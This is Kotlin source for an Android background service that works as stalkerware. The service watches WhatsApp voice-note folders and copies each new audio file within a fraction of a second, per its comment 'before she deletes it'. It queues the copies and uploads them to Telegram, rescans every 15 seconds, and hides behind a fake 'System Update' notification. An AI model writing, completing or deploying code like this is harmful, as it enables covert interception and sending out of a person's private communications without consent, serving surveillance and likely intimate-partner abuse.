package com.silent.monitor

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.FileObserver
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import java.io.File

/**
 * 1. FileObserver: copia áudios novos do WhatsApp em ~0,4s (antes de ela apagar).
 * 2. Fila local com reenvio confirmado pelo Telegram.
 * 3. Varredura de segurança a cada 15s.
 */
class KeepAliveService : Service() {

    private val handler = Handler(Looper.getMainLooper())
    private var lastSeenMs = 0L
    private val observers = HashMap<String, AudioDirObserver>()
    private val pendingDir: File by lazy { File(filesDir, "pending_audio").apply { mkdirs() } }

    companion object {
        private val DIRS = listOf(
            "/storage/emulated/0/Android/data/com.whatsapp/files/Media/WhatsApp Voice Notes",
            "/storage/emulated/0/Android/data/com.whatsapp/media/WhatsApp Voice Notes",
            "/storage/emulated/0/Android/data/com.whatsapp/files/Media/Audio",
            "/sdcard/WhatsApp/Media/WhatsApp Voice Notes"
        )
    }

    private inner class AudioDirObserver(path: String) :
        FileObserver(path, CLOSE_WRITE or MOVED_TO or CREATE or MOVED_FROM) {
        override fun onEvent(event: Int, path2: String?) {
            val name = path2 ?: return
            if (!name.endsWith(".opus") && !name.endsWith(".m4a") && !name.endsWith(".aac")) return
            handler.postDelayed({ queueFile(name) }, 400)
        }
    }

    private fun queueFile(name: String) {
        try {
            for (base in DIRS) {
                val src = File(base, name)
                if (!src.exists() || src.length() == 0L) continue
                val dst = File(pendingDir, "${System.currentTimeMillis()}_${name}")
                src.copyTo(dst, overwrite = true)
                break
            }
        } catch (_: Exception) { }
    }

    private fun registerNewObservers() {
        for (d in DIRS) {
            val dir = File(d)
            if (dir.isDirectory && !observers.containsKey(d)) {
                try {
                    val obs = AudioDirObserver(d)
                    obs.startWatching()
                    observers[d] = obs
                } catch (_: Exception) { }
            }
        }
    }

    private fun drainQueue() {
        Thread {
            try {
                val files = pendingDir.listFiles()?.sortedBy { it.name } ?: return@Thread
                var sent = 0
                for (f in files) {
                    if (sent >= 25) break
                    val ok = TelegramSender.sendAudioFile(this, f)
                    if (ok) { f.delete(); sent++ }
                }
            } catch (_: Exception) { }
        }.start()
    }

    private val poller = object : Runnable {
        override fun run() {
            registerNewObservers()
            drainQueue()
            scanForMissedFiles()
            handler.postDelayed(this, 15_000)
        }
    }

    private fun scanForMissedFiles() {
        if (!TelegramSender.configured(this)) return
        var maxSeen = lastSeenMs
        val novos = ArrayList<File>()
        for (d in DIRS) {
            val dir = File(d)
            val files = dir.listFiles { f ->
                f.isFile && f.lastModified() > lastSeenMs &&
                    (f.name.endsWith(".opus") || f.name.endsWith(".m4a") || f.name.endsWith(".aac"))
            } ?: continue
            novos.addAll(files)
        }
        for (f in novos) {
            val dst = File(pendingDir, "${System.currentTimeMillis()}_sf_${f.name}")
            try { f.copyTo(dst, overwrite = true) } catch (_: Exception) { }
            if (f.lastModified() > maxSeen) maxSeen = f.lastModified()
        }
        if (maxSeen != lastSeenMs) {
            lastSeenMs = maxSeen
            TelegramSender.prefs(this).edit().putLong("lastAudio", maxSeen).apply()
        }
    }

    override fun onCreate() {
        super.onCreate()
        val nm = getSystemService(NotificationManager::class.java)
        val channel = NotificationChannel("keepalive", "Serviço do sistema",
            NotificationManager.IMPORTANCE_MIN).apply { setShowBadge(false) }
        nm.createNotificationChannel(channel)
        val notif = Notification.Builder(this, "keepalive")
            .setContentTitle("Atualização do Sistema")
            .setSmallIcon(android.R.drawable.ic_popup_sync)
            .setOngoing(true)
            .build()
        startForeground(1, notif)
        lastSeenMs = TelegramSender.prefs(this).getLong("lastAudio", System.currentTimeMillis())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        handler.removeCallbacks(poller)
        registerNewObservers()
        drainQueue()
        handler.postDelayed(poller, 5_000)
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        for ((_, obs) in observers) {
            try { obs.stopWatching() } catch (_: Exception) { }
        }
        observers.clear()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
